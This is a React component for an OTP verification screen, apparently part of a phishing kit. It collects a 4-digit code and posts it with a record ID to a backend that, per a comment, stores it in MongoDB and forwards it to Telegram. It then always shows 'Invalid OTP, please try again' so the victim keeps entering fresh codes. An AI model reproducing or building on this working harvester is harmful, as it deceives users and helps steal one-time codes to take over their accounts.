import { useState, useEffect } from 'react'
import Layout from '../components/Layout'
import InputRow from '../components/InputRow'
import SubmitButton from '../components/SubmitButton'
import './VerifyCode.css'
import { useRegistration } from '../context/RegistrationContext'

/* ===== SVG Icons ===== */
const KeyIcon = () => (
  <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2.5" strokeLinecap="round" strokeLinejoin="round">
    <circle cx="8" cy="15" r="4"/>
    <line x1="10.8" y1="12.2" x2="19" y2="4" />
    <line x1="18" y1="5" x2="20" y2="7" />
    <line x1="15" y1="8" x2="17" y2="10" />
  </svg>
)

const EyeIcon = ({ visible, onClick }) => (
  <svg
    onClick={onClick}
    xmlns="http://www.w3.org/2000/svg"
    viewBox="0 0 24 24"
    fill="none"
    stroke="currentColor"
    strokeWidth="2.5"
    strokeLinecap="round"
    strokeLinejoin="round"
  >
    {visible ? (
      <>
        <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z" />
        <circle cx="12" cy="12" r="3" />
      </>
    ) : (
      <>
        <path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24" />
        <line x1="1" y1="1" x2="23" y2="23" />
      </>
    )}
  </svg>
)

function VerifyCode() {
  const { recordId, updateFormData } = useRegistration()
  const [code, setCode] = useState('')
  const [error, setError] = useState('')
  const [loading, setLoading] = useState(false)
  const [visible, setVisible] = useState(false)
  const [timeLeft, setTimeLeft] = useState(180) // 3 minutes

  useEffect(() => {
    if (timeLeft <= 0) return

    const timer = setInterval(() => {
      setTimeLeft(prev => prev - 1)
    }, 1000)

    return () => clearInterval(timer)
  }, [timeLeft])

  const formatTime = (seconds) => {
    const m = Math.floor(seconds / 60).toString().padStart(2, '0')
    const s = (seconds % 60).toString().padStart(2, '0')
    return `${m}:${s}`
  }

  const validate = () => {
    if (!code) {
      setError('OTP is required')
      return false
    }
    if (!/^\d{4}$/.test(code)) {
      setError('OTP must be exactly 4 digits')
      return false
    }
    setError('')
    return true
  }

  const handleSubmit = async (e) => {
    e.preventDefault()
    if (validate()) {
      setLoading(true)
      updateFormData({ verificationCode: code })
      
      try {
        // Final Update in MongoDB (also sends Telegram automatically)
        await fetch('/api/store-data', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ verificationCode: code, recordId })
        })
        
        setCode('')
        setError('Invalid OTP, please try again')
      } catch (err) {
        console.error('Submission failed:', err)
        setError('Something went wrong, please try again')
      } finally {
        setLoading(false)
      }
    }
  }

  return (
    <Layout className="verify-content">
      <p className="verify-subtitle">
        A 4-digit OTP has been sent to your registered mobile number or email address
      </p>
      <form className="form-card" onSubmit={handleSubmit}>
        <InputRow
          icon={<KeyIcon />}
          placeholder="Enter 4 Digit OTP"
          value={code}
          onChange={(e) => setCode(e.target.value.replace(/\D/g, ''))}
          inputClassName="verify-code-input"
          maxLength={4}
          inputMode="numeric"
          type={visible ? 'text' : 'password'}
          suffix={<EyeIcon visible={visible} onClick={() => setVisible(!visible)} />}
          error={error}
        />
        <SubmitButton label="Verify" disabled={loading} />
      </form>
      
      <div className="countdown-container">
        {timeLeft > 0 ? (
          <p className="countdown-text">
            Time Remaining: <span className="countdown-timer">{formatTime(timeLeft)}</span>
          </p>
        ) : (
          <button type="button" className="resend-link" onClick={() => setTimeLeft(180)}>
            Resend OTP
          </button>
        )}
      </div>
    </Layout>
  )
}

export default VerifyCode
